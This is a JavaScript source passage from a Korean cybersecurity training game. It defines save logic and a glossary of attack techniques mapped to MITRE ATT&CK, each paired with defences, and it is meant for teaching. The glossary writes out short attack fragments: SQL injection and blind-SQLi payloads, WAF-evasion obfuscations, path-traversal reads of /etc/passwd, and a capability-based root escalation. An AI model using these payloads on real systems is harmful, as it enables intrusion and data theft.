// 창과 방패 (Spear & Shield) · Copyright (c) 2026 Jisu0917. All rights reserved. 무단 복제·수정·재배포 금지 — LICENSE 참고
'use strict';
/* 창과 방패 — 사건 조사실(작전실). 전부 스크립트된 교육용 시뮬레이션이다.
   창: 가상 ubuntu-arena에서 파일/터미널로 root까지의 경로를 찾아 flag(보석)를 연다.
   방패: 관제탑에서 wazuh/suricata 신호를 읽고 단계마다 올바른 방어 모션을 취해 실시간으로 막는다.
   실제 익스플로잇/도구는 없다 — 자료 열람·설정 오류 같은 개념을 '이렇게 생겼다' 수준으로 체험시킨다. */
const CSS = { red: '#e8553f', blue: '#4fb3e8', honey: '#f2b33d', ok: '#6fd49a', ink: '#f1ede4', muted: '#9aa3b2' };
const byId = id => document.getElementById(id);
const esc = s => String(s).replace(/[&<>]/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;' }[c]));

/* ───────── 저장 / 보상 ───────── */
const SAVE = 'ss_incident';
const isObj = v => !!v && typeof v === 'object' && !Array.isArray(v);
const G_DEFAULT = () => ({ items: {}, codex: {}, ach: {}, tokens: 0, medals: 0, cleared: {}, diff: 'normal' });
let saveRecovered = false;
function loadG() { // 손상된 저장값은 항목별로 버리고 기본값으로 채운다
  const g = G_DEFAULT(); let raw = null;
  try { raw = localStorage.getItem(SAVE); } catch (e) { return g; }
  if (raw === null || raw === '') return g;
  let s; try { s = JSON.parse(raw); } catch (e) { s = null; }
  if (!isObj(s)) { saveRecovered = true; return g; }
  const bad = () => { saveRecovered = true; };
  ['items', 'codex', 'ach', 'cleared'].forEach(k => { if (k in s) { if (isObj(s[k])) g[k] = s[k]; else bad(); } });
  ['tokens', 'medals', 'ops'].forEach(k => { if (k in s) { if (Number.isFinite(s[k]) && s[k] >= 0) g[k] = Math.floor(s[k]); else bad(); } });
  if ('diff' in s) { if (['easy', 'normal', 'hard'].includes(s.diff)) g.diff = s.diff; else bad(); }
  if ('daily' in s) { if (isObj(s.daily) && typeof s.daily.last === 'string' && Number.isFinite(s.daily.streak)) g.daily = { last: s.daily.last, streak: s.daily.streak }; else bad(); }
  if (s.annDismissed === true) g.annDismissed = true;
  if (s.onboarded === true) g.onboarded = true;
  return g;
}
const G = loadG();
function persist() { try { localStorage.setItem(SAVE, JSON.stringify(G)); localStorage.setItem('ss_insight', String(G.tokens || 0)); } catch (e) {} }
function resetSaveData() {
  Object.keys(G).forEach(k => delete G[k]); Object.assign(G, G_DEFAULT()); persist(); clearRun();
}
const ITEMS = {
  keyring: { ic: '🗝️', nm: '탈취한 열쇠고리', ds: '창 작전으로 flag를 열었다' },
  lens: { ic: '🔍', nm: '탐문의 렌즈', ds: '힌트 없이 해결했다' },
  shield: { ic: '🛡️', nm: '수호자의 인장', ds: '방패 작전으로 침입을 막았다' },
  siem: { ic: '📡', nm: 'SIEM 도면', ds: '관제 신호를 정확히 읽었다' },
  crown: { ic: '👑', nm: '감찰 왕관', ds: '모든 작전을 해결했다' },
};
const CODEX = {
  cred: { nm: '자료에 남은 자격증명', c: '설정·메모·히스토리에 남은 비밀번호가 가장 흔한 침투 경로다. 평문 비밀은 파일에 두지 않는다.' },
  sudo: { nm: 'sudo 설정 오류', c: 'NOPASSWD나 넓은 규칙은 일반 계정을 root로 만든다. 꼭 필요한 명령만, 사람별로 좁게.' },
  detect: { nm: '맥락이 있는 탐지', c: 'wazuh·suricata 신호는 단독으로는 애매하다. 작업표·출처·연쇄를 묶어야 공격이 보인다.' },
  respond: { nm: '단계별 대응', c: '정찰엔 관찰, 자격증명 접근엔 계정 잠금, 권한상승엔 세션 차단 — 단계에 맞는 모션이 있다.' },
  histcred: { nm: '명령 기록에 남은 비밀', c: '셸 명령 기록(.bash_history)엔 지난 명령이 그대로 남는다. 비번을 명령줄에 쓰면 거기 박제된다 — 환경변수나 비번 프롬프트를 쓰자.' },
  scriptcred: { nm: '스크립트에 박힌 비밀', c: '스크립트에 비번을 하드코딩하면 그 파일을 읽을 수 있는 누구나 비번을 얻는다. 비밀은 금고(vault)·환경변수로 분리.' },
  perm: { nm: '느슨한 파일 권한', c: '민감한 파일이 그룹·전체 읽기로 열려 있으면 권한상승 없이도 새어나간다. 소유자·그룹·others 권한을 최소로.' },
  suid: { nm: 'SUID 바이너리 악용', c: 'setuid 비트가 걸린 프로그램은 소유자(root) 권한으로 실행된다. 꼭 필요한 것만 남기고, 주기적으로 감사한다.' },
  cron: { nm: 'Cron 작업 악용', c: 'root cron이 도는 스크립트를 일반 사용자가 쓸 수 있으면 root 명령을 주입할 수 있다. cron 스크립트의 소유자·권한을 root 전용으로.' },
  docker: { nm: 'Docker 그룹 탈출', c: 'docker 그룹에 속하면 호스트의 아무 디렉터리를 컨테이너에 마운트해 root 파일을 읽을 수 있다. docker 그룹은 최소 인원만, rootless 모드를 쓴다.' },
  portscan: { nm: '포트 스캔의 의미', c: '열린 포트 = 공격 표면. 쓰지 않는 포트를 닫고, 방화벽·IDS로 스캔 자체를 탐지한다.' },
  enumuser: { nm: '사용자 열거 방지', c: '웹·에러 메시지·직원 목록이 계정을 노출한다. 로그인 실패 메시지를 통일하고 불필요한 정보를 감춘다.' },
  weakpw: { nm: '약한 비밀번호', c: '사전 공격은 흔한 단어 조합을 순식간에 대입한다. 긴·무작위·고유한 비밀번호 + MFA가 방어의 기본.' },
  decoy: { nm: '미끼(허니팟)의 가치', c: '진짜처럼 보이는 가짜 자격증명을 심어두면, 그걸 쓰는 순간 공격자가 드러난다. 공격자는 단서의 출처·용도를 늘 의심해야 한다.' },
  snmp: { nm: 'SNMP 정보 노출', c: 'SNMP community string이 public이면 시스템 정보·계정·프로세스 목록이 그대로 노출된다. SNMPv3 인증으로 전환하고 community string을 변경하라.' },
  x11vuln: { nm: 'X11 인증 미설정', c: 'xhost +로 열린 X11 서버는 화면을 도청·캡처당한다. xhost 접근을 제한하고 MIT-MAGIC-COOKIE 인증을 사용하라.' },
  screencap: { nm: '화면 도청 위험', c: 'X11 접근 권한이 있으면 xwd·xspy로 화면과 키 입력을 실시간 도청할 수 있다. 디스플레이 접근 제어를 강화하라.' },
  nfsleak: { nm: 'NFS 공유 노출', c: 'no_root_squash 옵션의 NFS 공유는 원격 root가 로컬 root 권한을 그대로 가진다. 공유 범위를 최소화하고 root_squash를 적용하라.' },
  weakperm: { nm: '느슨한 공유 권한', c: 'NFS·SMB 공유에 민감 파일이 전체 읽기로 열려 있으면 네트워크의 누구나 접근한다. 공유 권한과 파일 권한을 함께 점검하라.' },
  cronpersist: { nm: 'Cron 기반 지속성', c: 'root cron이 실행하는 스크립트가 세계 쓰기 가능(world-writable)이면 누구나 root 명령을 주입해 shadow 접근 등 지속성을 확보할 수 있다. cron 스크립트 권한을 root 전용(0700)으로 제한하라.' },
  portclass: { nm: '포트 분류 체계', c: 'Well-known(0~1023)은 root 권한이 필요한 표준 서비스, Registered(1024~49151)는 등록된 앱 포트, Dynamic(49152~65535)는 임시 포트다. 불필요한 포트를 닫고 방화벽으로 접근을 제한하라.' },
  activerecon: { nm: '능동 vs 수동 정찰', c: '능동 정찰(nmap, nikto)은 대상에 패킷을 보내 IDS에 탐지된다. 수동 정찰(tcpdump, netdiscover -p)은 트래픽을 수신만 하므로 탐지가 어렵다. 공격자는 수동→능동 순서로, 방어자는 양쪽 모두를 감시해야 한다.' },
  solarisexploit: { nm: 'Solaris CDE 권한 상승 (CVE-2017-3622)', c: 'CDE dtappgather의 디렉터리 순회 취약점으로 로컬 권한을 root로 상승시킬 수 있다. EXTREMEPARR 익스플로잇은 안티포렌식 기능까지 갖추고 있어 흔적을 남기지 않는다. Solaris 7~10, 11(CDE 설치 시) 영향. 대책: CDE 비활성화, 최신 패치 적용.' },
  dirtraversal: { nm: '디렉터리 순회 공격', c: '한 단계만 이동해도 디렉터리 순회 취약점이다. 상위 디렉터리에 접근할 수 있으면 악성 코드를 주입해 root 권한을 얻을 수 있다. Solaris dtappgather 같은 setuid 프로그램이 경로를 검증하지 않으면 치명적이다.' },
  antiforensic: { nm: '안티포렌식', c: 'EXTREMEPARR은 공격 흔적을 지우는 안티포렌식 기능을 내장하고 있다. 파일 타임스탬프 조작, 로그 삭제, 익스플로잇 파일 자체 삭제 등으로 포렌식 분석을 방해한다. 방어: 무결성 모니터링(AIDE, Tripwire), 중앙 집중식 로그.' },
  sqli: { nm: 'SQL Injection', c: '웹 앱의 입력 필드에 악성 SQL 쿼리를 주입해 DBMS가 정상 범위를 벗어나게 만든다. \' OR 1=1 -- 같은 패턴으로 로그인을 우회하거나, UNION SELECT로 다른 테이블 데이터를 빼낸다. 방어: Prepared Statement(매개변수 바인딩), 입력 검증, WAF.' },
  flatfiledb: { nm: 'Flat-file DB (CSV)', c: '관계형 DB 없이 CSV·텍스트 파일에 데이터를 저장하는 방식. 파일시스템 권한에 전적으로 의존하므로, 파일 접근 = 전체 데이터 노출. DB 수준 인증·권한 분리가 없다.' },
  rdbms: { nm: '관계형 데이터베이스(RDBMS)', c: '행(row)·열(column) 기반 테이블에 데이터를 저장한다. 기본 키(PK)로 레코드를 유일 식별하고, 외래 키(FK)로 테이블 간 관계를 맺는다. Oracle, MySQL, MSSQL 등. SQL로 질의·조작한다.' },
  nosqlnoauth: { nm: 'NoSQL 무인증 DB', c: 'MongoDB, CouchDB 등 NoSQL DB는 JSON/BSON 문서 기반으로 유연하지만, 기본 설치 시 인증이 꺼져 있는 경우가 많다(NoAuth). 네트워크에서 접근만 되면 모든 데이터를 읽고 쓸 수 있다. 방어: 인증 활성화, 바인드 주소 제한.' },
  unioninj: { nm: 'UNION SQL Injection', c: 'UNION SELECT를 원래 쿼리에 결합해 다른 테이블(users, passwords)의 데이터를 한 번에 추출한다. 컬럼 수를 맞춰야 하므로 ORDER BY나 NULL 컬럼으로 먼저 구조를 파악한다. sqlmap 같은 도구가 이 과정을 자동화한다.' },
  blob: { nm: 'BLOB (이진 대형 객체)', c: 'Binary Large Object — DB에 이미지·문서·실행파일 등 이진 데이터를 저장하는 타입. SQL Injection으로 BLOB를 추출하면 민감한 파일이 유출될 수 있다. 대용량 BLOB는 파일시스템 저장 + DB에 경로만 두는 것이 안전하다.' },
  udf: { nm: 'UDF (사용자 정의 함수)', c: 'User Defined Function — DBMS에서 호스트 OS의 코드를 실행할 수 있게 하는 함수. 충분한 권한(FILE, INSERT)이 있으면 UDF로 sys_exec() 같은 OS 명령을 실행할 수 있다. 방어: DB 계정 최소 권한, plugin_dir 접근 제한.' },
  dbfilepriv: { nm: 'DB FILE 권한 남용 (load_file)', c: '외부에 노출된 MySQL의 약한 root 계정을 뚫으면 DB 전체를 장악한다. root가 FILE 권한을 갖고 secure_file_priv가 비어 있으면 load_file()로 /etc/passwd·/root/flag 같은 서버 파일을 직접 읽는다. 방어: VLAN·방화벽으로 3306 격리, 강한 비밀번호·계정 잠금, 외부(%) host 제한, FILE 권한 제거·secure_file_priv 지정, 저장 데이터 암호화.' },
  storedproc: { nm: '저장 프로시저', c: 'Stored Procedure — CALL로 호출하는 사전 컴파일된 SQL 명령 묶음. UDF와 비슷하지만 DB 내 데이터 수정·트랜잭션 등의 기능도 있다. 악용 시 대량 데이터 변조나 권한 상승에 쓰일 수 있다.' },
  infschema: { nm: 'information_schema', c: 'MySQL이 스스로 관리하는 메타데이터 DB(Data Dictionary). 테이블 구조, 컬럼명, 권한, 사용자 등 모든 메타정보를 담고 있어 SQL Injection 시 DB 구조 파악에 필수적이다. 접근 제한이 어렵다.' },
  dbpentest: { nm: 'DB 침투 8단계', c: '① DB 접근 방법 탐색 ② 스키마 추출(information_schema) ③ 유용한 데이터 검색 ④ 접근 권한·보안 통제 점검 ⑤ DBA 권한 획득 ⑥ 외부 파일시스템 접근 ⑦ UDF로 임의 코드 실행 ⑧ 호스트 권한 상승. 방어: 각 단계마다 최소 권한·감사·모니터링.' },
  trojan: { nm: '트로이 목마', c: '정상 프로그램으로 위장해 사용자가 직접 실행하게 만드는 악성 소프트웨어. "보안 패치"·"업데이트"를 가장한 스크립트가 대표적이다. 방어: 발신 도메인 확인, 외부 스크립트 코드 검토, 무결성 모니터링.' },
  c2: { nm: 'C2(Command & Control)', c: '공격자가 침투한 시스템을 원격 제어하는 채널. 주기적 비콘(beacon)으로 C2 서버에 연결해 명령을 받는다. cron·서비스로 지속성을 확보한다. 방어: 이상 외부 통신 탐지, DNS 필터링, 비콘 패턴 분석.' },
  masquerade: { nm: '위장(Masquerading)', c: '악성 파일을 정상 시스템 파일처럼 보이게 이름·경로를 꾸미는 기법. .sysmond(시스템 데몬 흉내), security-update.sh(보안 패치 흉내) 등. 방어: 파일 해시·서명 검증, 실행 파일 화이트리스트.' },
  persistence: { nm: '지속성(Persistence)', c: '재부팅·로그아웃 후에도 접근을 유지하는 메커니즘. cron 등록, 서비스 생성, SUID 백도어 설치 등이 있다. 방어: cron·서비스·SUID를 주기적 감사, 무결성 모니터링(AIDE/Tripwire).' },
  socialeng: { nm: '사회공학(Social Engineering)', c: '기술이 아닌 사람의 심리를 공략하는 공격. 긴급함·권위·두려움을 이용해 판단력을 흐린다. "긴급 패치 적용 필요" 같은 메일이 대표적. 방어: 보안 인식 교육, 의심스러운 요청은 별도 채널로 확인.' },
  ldapanon: { nm: 'LDAP 익명 바인딩', c: 'LDAP 서버가 Anonymous Bind을 허용하면 인증 없이 디렉터리를 검색할 수 있다. AD 환경에서 사용자·그룹·OU가 모두 노출된다. 방어: 익명 바인딩 비활성화, LDAPS(TLS), 접근 제어 목록(ACL) 적용.' },
  weberrenum: { nm: '웹 로그인 응답 차이 열거', c: '로그인 실패 시 "사용자가 존재하지 않습니다"와 "비밀번호가 틀렸습니다"처럼 서로 다른 에러 메시지는 유효 계정을 알려주는 오라클이다. 응답 시간 차이(타이밍 공격)로도 열거 가능. 방어: 에러 메시지를 "인증 실패"로 통일, 속도 제한.' },
  netsniff: { nm: '네트워크 스니핑 (T1040)', c: '평문 프로토콜(HTTP 로그인, FTP) 트래픽을 tcpdump·Wireshark로 캡처하면 자격증명이 보인다. ARP 스푸핑(bettercap)이나 LLMNR 포이즌(Responder)으로 트래픽을 가로채기도 한다. 가장 "조용한" 전술이라 SIEM이 L2를 거의 못 본다. 방어: TLS 전환, arpwatch/DAI, 평문 폐기.' },
  memdump: { nm: '메모리 자격증명 탈취 (T1003)', c: '리눅스에서 /proc/PID/environ이나 mimipenguin으로 실행 중인 프로세스의 환경변수·메모리에서 평문 비밀번호를 추출한다. 가장 "시끄러운" 전술이라 Sysmon(EID1 프로세스 생성, EID10 LSASS 접근)+Wazuh로 바로 탐지된다. 방어: 프로세스 접근 제한, ptrace_scope=1, 환경변수에 비밀번호 금지.' },
  keytheft: { nm: 'SSH 키 탈취 (T1552.004)', c: '다른 사용자의 홈에서 .ssh/id_rsa(개인키)를 복사하면 비밀번호를 모르고도 그 계정으로 SSH 로그인할 수 있다. 에이전트 포워딩이 켜져 있으면 메모리에서 키를 빼올 수도 있다. 방어: 키 파일 0600+chattr, authorized_keys에 from= 제한, 에이전트 포워딩 비활성화.' },
  tokensteal: { nm: '토큰·세션 재사용 (T1550)', c: '웹 JWT, API 키, .env 파일의 토큰을 탈취해 비밀번호 없이 권한을 행사한다. 토큰이 긴 만료를 가지거나 회전하지 않으면 장기 접근이 가능하다. 방어: 토큰 단기 만료, IP 바인딩, .env 파일 접근 제한, 토큰 사용 로그.' },
  burpsuite: { nm: 'BurpSuite (HTTP 프록시)', c: 'PortSwigger사의 웹 보안 테스트 도구. 브라우저와 서버 사이에 프록시로 끼어들어 HTTP 요청·응답을 가로채고 수정할 수 있다. Intercept 탭에서 요청을 멈추고, Repeater로 반복 전송, Decoder로 인코딩 변환. 쿠키·헤더·파라미터를 실시간 조작해 인증 우회·권한 상승을 테스트한다. 방어: HTTPS 강제, 서버 측 세션 검증, Secure/HttpOnly 쿠키.' },
  cookietamper: { nm: '쿠키 변조 (Cookie Tampering)', c: 'HTTP 쿠키는 클라이언트에 저장되므로 프록시나 개발자 도구로 쉽게 수정할 수 있다. role=user를 role=admin으로 바꾸면 서버가 검증하지 않을 경우 권한이 상승한다. JWT 서명 없는 쿠키, 평문 role 필드가 대표적 취약점. 방어: 서버 측 세션 저장, 쿠키 서명(HMAC), HttpOnly+Secure 플래그, 역할은 DB에서 조회.' },
  brokenaccess: { nm: '권한 정책 우회 (Broken Access Control, OWASP A01)', c: '서버가 요청자의 권한을 제대로 검증하지 않아 낮은 권한 사용자가 관리자 기능이나 타인의 리소스에 접근하는 취약점으로, OWASP Top 10의 1위다. IDOR(식별자만 바꿔 남의 데이터 조회), 함수 수준 인가 누락(관리자 API를 일반 사용자가 호출), 기본 허용(default allow=true) 정책이 대표적이다. 방어: 기본 거부(deny by default) + 역할·소유권 검증, 서버 측 인가(OPA 등 정책 엔진으로 중앙화), 객체 참조마다 접근 제어, API 게이트웨이에서 역할 강제, 인가 결정 로그 모니터링.' },
  credstuffing: { nm: '크리덴셜 스터핑 / 봇 플러드 (Credential Stuffing)', c: '다른 서비스에서 유출된 아이디·비밀번호 목록을 봇넷으로 로그인 폼에 대량 자동 대입하는 공격이다. 비밀번호 재사용 때문에 일부가 성공하며, 수많은 IP에서 분산 요청해 단순 IP 차단을 우회한다. 흔히 인터넷에 노출된 내부 관리 패널 스캔과 병행된다. 방어: 엣지 Rate limiting + 봇 관리(Cloudflare 등)로 폭주 억제, MFA(OTP) 강제 — 비밀번호만으로는 로그인 불가, 무차별 대입 보호(계정 잠금), 유출 비밀번호 차단, 그리고 내부 서비스는 공개 노출 대신 제로트러스트(Tailscale 등 tailnet + ACL)로 비공개화. 즉시 억제(Rate limit) → 근본 차단(MFA·제로트러스트)이 핵심.' },
  httpintercept: { nm: 'HTTP 가로채기 (Interception)', c: '프록시 도구(BurpSuite, mitmproxy)가 클라이언트와 서버 사이에서 HTTP 트래픽을 가로채는 기법. TLS가 없으면 평문 쿠키·자격증명이 그대로 보인다. HSTS가 없으면 SSL Stripping으로 HTTPS도 우회 가능. 방어: HSTS, Certificate Pinning, 프록시 탐지.' },
  ssrf: { nm: 'SSRF (Server-Side Request Forgery)', c: '서버가 사용자 입력 URL을 검증 없이 요청하면 내부 네트워크(127.0.0.1, 169.254.169.254 등)에 접근할 수 있다. 클라우드 메타데이터·내부 관리 패널·DB가 노출된다. 방어: URL 화이트리스트, 내부 IP 대역 차단, DNS 리바인딩 방지.' },
  lfi: { nm: 'LFI (Local File Inclusion)', c: '웹 앱이 파일 경로를 사용자 입력에서 받아 include/require하면 ../../etc/passwd 같은 경로 순회로 서버 파일을 읽을 수 있다. 로그 포이즈닝(access.log에 PHP 주입)으로 RCE까지 가능. 방어: 파일 경로 화이트리스트, realpath() 검증, open_basedir.' },
  jwtweakness: { nm: 'JWT 조작 (Weak Secret)', c: 'JWT 서명에 약한 비밀키(secret, password123 등)를 쓰면 brute-force로 키를 알아내 토큰을 위조할 수 있다. alg:none 공격은 서명 검증 자체를 건너뛴다. 방어: 강한 비밀키(256비트+), RS256 비대칭 서명, alg 헤더 검증.' },
  dnstransfer: { nm: 'DNS Zone Transfer (AXFR)', c: 'DNS 서버가 zone transfer를 제한하지 않으면 dig axfr로 전체 도메인 레코드를 덤프할 수 있다. 내부 호스트명, 숨겨진 서비스, 관리자 패널이 드러난다. 방어: zone transfer를 세컨더리 DNS에만 허용, TSIG 인증.' },
  capabuse: { nm: 'Linux Capabilities 악용', c: 'setuid 대신 세분화된 capabilities(cap_setuid, cap_dac_override 등)가 바이너리에 설정되어 있으면 root 없이도 특정 권한 작업이 가능하다. python3에 cap_setuid가 걸리면 os.setuid(0)으로 root가 된다. 방어: 불필요한 capability 제거, getcap 정기 감사.' },
  pathhijack: { nm: 'PATH 하이재킹', c: 'root cron이나 SUID 프로그램이 절대 경로 없이 명령을 호출하면(예: service restart), PATH 앞에 쓰기 가능한 디렉터리가 있을 때 같은 이름의 악성 스크립트를 심어 root로 실행시킬 수 있다. 방어: 스크립트에 절대 경로 사용, PATH 고정, secure_path.' },
  passwdwrite: { nm: '/etc/passwd 쓰기 가능', c: '/etc/passwd가 세계 쓰기 가능(o+w)이면 UID 0인 사용자를 추가해 root 접근을 얻을 수 있다. openssl passwd로 해시를 만들어 넣으면 su로 전환 가능. 방어: /etc/passwd 권한 644(소유자 root), 무결성 모니터링, chattr +i.' },
  kernelexploit: { nm: '커널 익스플로잇', c: '취약한 커널 버전에서 DirtyPipe(CVE-2022-0847), DirtyCow(CVE-2016-5195) 같은 로컬 권한 상승 취약점을 악용해 root를 얻는다. 커널 취약점은 모든 프로세스에 영향을 미치므로 가장 강력하다. 방어: 커널 최신 패치, 라이브패치(livepatch) 적용, seccomp 필터링.' },
  tshark: { nm: 'tshark (터미널 Wireshark)', c: 'Wireshark의 CLI 버전. GUI 없이 터미널에서 패킷을 캡처·분석한다. 디스플레이 필터(-Y)로 http.cookie, ftp.response.arg 등 특정 프로토콜 필드를 정밀 추출할 수 있다. pcap 파일도 읽을 수 있어(-r) tcpdump 캡처 → tshark 분석 워크플로에 적합. 방어: 평문 프로토콜 폐기, TLS 전환.' },
  wireshark: { nm: 'Wireshark (패킷 분석기)', c: '세계에서 가장 많이 쓰이는 오픈소스 네트워크 프로토콜 분석기. Gerald Combs가 1998년 Ethereal로 시작. L2~L7 패킷을 캡처·디코딩하며, 디스플레이 필터(ip.addr, tcp.flags, http.request.method)로 수천 개의 프로토콜을 정밀 분석한다. 수동(passive) 도구라 IDS에 탐지되지 않는다. 방어: 평문 프로토콜 폐기, TLS 전환, 네트워크 세그멘테이션.' },
  owaspzap: { nm: 'OWASP ZAP (웹 취약점 스캐너)', c: 'OWASP에서 관리하던 오픈소스 웹 애플리케이션 보안 스캐너(현재 Checkmarx). Spider로 사이트를 크롤링하고, Active Scan으로 XSS·SQLi·CSRF·보안 헤더 누락 등 알려진 취약점을 자동 탐지한다. 패시브 스캔은 프록시 통과 트래픽에서 취약점을 감지하고, 능동 스캔은 직접 공격 패턴을 전송한다. Alerts에 High/Medium/Low/Info 등급으로 결과를 분류하며 CWE·WASC ID로 표준화된 취약점 정보를 제공한다. 방어: 보안 헤더 설정(CSP, HSTS, X-Frame-Options), 입력값 검증, WAF 도입, 정기적 취약점 스캔.' },
  blindsqli: { nm: 'Blind SQL Injection', c: '화면에 데이터·에러가 안 보일 때 쓰는 기법. 참/거짓(Boolean): AND 1=1(정상) vs AND 1=2(빈 응답)의 차이를 오라클 삼아, ASCII(SUBSTRING(컬럼,N,1))>K 를 이진탐색하며 한 글자씩 복원한다. 시간지연(Time-based): IF(조건,SLEEP(5),0) 로 응답 지연 여부로 참/거짓을 판별한다(응답이 똑같이 보여도 통함). 길이는 LENGTH()로 먼저 구한다. 자동화는 sqlmap(요청량 많아 시끄러움). 방어: 서버 측 입력 검증, Prepared Statement, WAF, DB 에러 미노출.' },
  webappscan: { nm: '웹앱 종합 스캔', c: 'ZAP(OWASP), Skipfish(Google), dirb, Nikto 등 여러 도구를 조합해 웹 애플리케이션의 취약점을 종합적으로 탐지한다. 각 도구의 강점이 다르므로 병행 사용이 효과적이다. ZAP: Spider+Active Scan으로 XSS/SQLi/CSRF. Skipfish: 폼 포이즈닝+OWASP Top 10. dirb: 디렉터리 브루트포스. 방어: 보안 헤더 설정, 민감 파일 접근 차단, 정기 스캔.' },
  wafbypass: { nm: 'WAF 우회 (ModSecurity)', c: 'WAF(ModSecurity+OWASP CRS)는 요청에서 알려진 공격 시그니처(UNION SELECT, OR 1=1 등)를 탐지해 차단(rule 942xxx)한다. 공격자는 정규식 시그니처를 피하려고 ①인라인 주석 삽입(UN/**/ION SE/**/LECT), ②대소문자 변형(UnIoN sElEcT), ③URL 인코딩(%55NION)·이중 인코딩으로 페이로드를 난독화한다. 방어: 음성(blacklist)이 아닌 양성(positive) 보안 모델, 매칭 전 정규화(normalize)·디코딩, Paranoia Level 상향, 근본적으로 Prepared Statement.' },
};
// MITRE ATT&CK — 공격 한 수마다 실무 프레임워크의 기법으로 매핑(방어 교육용)
const ATTACK = {
  recon:      { id: 'T1595',     nm: '능동 스캔',             ds: '포트·서비스를 훑어 공격 표면을 찾는다. 방어: 외부 노출 최소화, 스캔 탐지 규칙.' },
  cred:       { id: 'T1552.001', nm: '파일 속 자격증명',       ds: '설정·메모에 남은 평문 비번을 줍는다. 방어: 비밀은 금고(vault)·비밀관리로 분리.' },
  histcred:   { id: 'T1552.003', nm: 'Bash 히스토리 속 비밀',  ds: '명령 기록에 박힌 비번을 줍는다. 방어: 비번을 명령줄에 쓰지 않기, 히스토리 관리.' },
  scriptcred: { id: 'T1552.001', nm: '스크립트 속 자격증명',   ds: '스크립트에 하드코딩된 비번을 줍는다. 방어: 환경변수·금고로 분리.' },
  valid:      { id: 'T1078',     nm: '유효 계정',             ds: '훔친 계정으로 정상 로그인한다. 방어: 비번 회전·MFA·이상 로그인 탐지.' },
  sudo:       { id: 'T1548.003', nm: 'sudo 권한 남용',        ds: 'NOPASSWD·넓은 sudo 규칙으로 root 명령을 실행한다. 방어: 최소 권한 sudoers.' },
  perm:       { id: 'T1222',     nm: '느슨한 파일 권한',       ds: '민감 파일이 그룹·전체 읽기로 열려 있다. 방어: 소유자·권한을 최소로.' },
  suid:       { id: 'T1548.001', nm: 'SUID 바이너리 악용',     ds: 'setuid 비트가 걸린 프로그램을 이용해 root 권한으로 실행한다. 방어: 불필요 SUID 제거, 감사.' },
  cron:       { id: 'T1053.003', nm: 'Cron 작업 악용',         ds: 'root cron이 실행하는 스크립트를 변조해 권한을 탈취한다. 방어: cron 스크립트 쓰기 권한 제한.' },
  cronpersist: { id: 'T1053.003', nm: 'Cron 기반 지속성',      ds: 'root cron 스크립트가 세계 쓰기 가능하여 명령을 주입해 shadow 접근 등 지속 권한을 확보한다. 방어: cron 스크립트 권한 제한, 무결성 모니터링.' },
  docker:     { id: 'T1611',     nm: '컨테이너 탈출',          ds: 'docker 그룹 소속으로 호스트 파일시스템에 접근한다. 방어: docker 그룹 최소 인원, rootless 모드.' },
  enum:       { id: 'T1589',     nm: '피해자 정보 수집',       ds: '웹·공개 소스에서 직원 이름·계정을 알아낸다. 방어: 직원 목록 비공개, 불필요한 정보 노출 차단.' },
  bruteforce: { id: 'T1110',     nm: '무차별 대입',            ds: '사전/패턴으로 비밀번호를 대입 공격한다. 방어: 계정 잠금, MFA, 로그인 속도 제한.' },
  webdisco:   { id: 'T1083',     nm: '파일·디렉터리 탐색',     ds: '웹 서버의 숨겨진 경로(.env, backup)를 탐색한다. 방어: 불필요 파일 제거, 디렉터리 인덱싱 차단.' },
  initacc:    { id: 'T1078.001', nm: '기본/유출 계정',         ds: '공개된 기본 비밀번호나 유출된 자격증명으로 접속한다. 방어: 기본 비번 변경, 유출 감시.' },
  lateral:    { id: 'T1021.004', nm: '횡이동 (SSH)',           ds: '이미 침투한 호스트에서 내부 서버로 SSH 접속한다. 방어: 내부 세그먼트 격리, SSH 모니터링.' },
  solarislpe: { id: 'T1068',     nm: 'Solaris CDE 취약점 악용', ds: 'CVE-2017-3622 디렉터리 순회 취약점으로 dtappgather를 악용해 로컬 권한을 root로 상승시킨다. 방어: CDE 비활성화, 패치 적용.' },
  ftpupload:  { id: 'T1105',     nm: '도구 전송 (FTP)',          ds: 'FTP를 통해 공격 도구를 타겟 서버에 업로드한다. 방어: FTP 비활성화, SFTP/SCP 사용, 파일 무결성 모니터링.' },
  sqlinject:  { id: 'T1190',     nm: 'SQL Injection',            ds: '웹 앱 입력에 악성 SQL을 주입해 인증 우회·데이터 유출을 일으킨다. 방어: Prepared Statement, 입력 검증, WAF.' },
  nosqlaccess:{ id: 'T1190',     nm: 'NoSQL 무인증 접근',        ds: '인증 없이 열린 MongoDB/CouchDB에 직접 접속해 전체 데이터를 덤프한다. 방어: 인증 활성화, 바인드 주소 제한.' },
  dbdump:     { id: 'T1005',     nm: '데이터베이스 덤프',        ds: 'DB에서 사용자 테이블·비밀번호 해시를 대량 추출한다. 방어: DB 접근 권한 최소화, 암호화 저장, 감사 로그.' },
  mysqludf:   { id: 'T1505.001', nm: 'MySQL UDF 코드 실행',      ds: 'DBA 권한으로 UDF를 생성해 sys_exec()로 OS 명령을 실행, 호스트 파일시스템을 조작한다. 방어: DB 계정 최소 권한, plugin_dir 접근 제한, UDF 감사.' },
  phishing:   { id: 'T1566',     nm: '피싱',                   ds: '가짜 메일·메시지로 사용자를 속여 악성 파일을 받게 하거나 자격증명을 빼낸다. 방어: 발신 도메인 확인, 첨부파일 샌드박스, 보안 인식 교육.' },
  userexec:   { id: 'T1204',     nm: '사용자 실행',             ds: '사용자가 직접 악성 파일을 실행하도록 유도한다. "보안 패치", "업데이트" 등으로 위장. 방어: 실행 전 코드 검토, 실행 권한 제한, 화이트리스트.' },
  masquerade: { id: 'T1036',     nm: '위장(Masquerading)',      ds: '악성 파일을 정상 파일명·경로로 꾸며 탐지를 피한다. 방어: 파일 해시 검증, 서명 확인, 화이트리스트.' },
  c2:         { id: 'T1071',     nm: 'C2 채널',                ds: '침투 후 공격자 서버와 주기적으로 통신해 명령을 받는다. 방어: 이상 외부 통신 탐지, DNS 필터링, 비콘 패턴 분석.' },
  exfil:      { id: 'T1041',     nm: 'C2 경유 유출',            ds: 'C2 채널을 통해 훔친 데이터를 외부로 빼낸다. 방어: DLP, 이상 트래픽 양 모니터링, 암호화 통신 검사.' },
  snmpenum:   { id: 'T1046',     nm: 'SNMP 열거',               ds: 'SNMP community string으로 시스템 정보·계정 목록을 수집한다. 방어: SNMPv3 전환, community string 변경, ACL 적용.' },
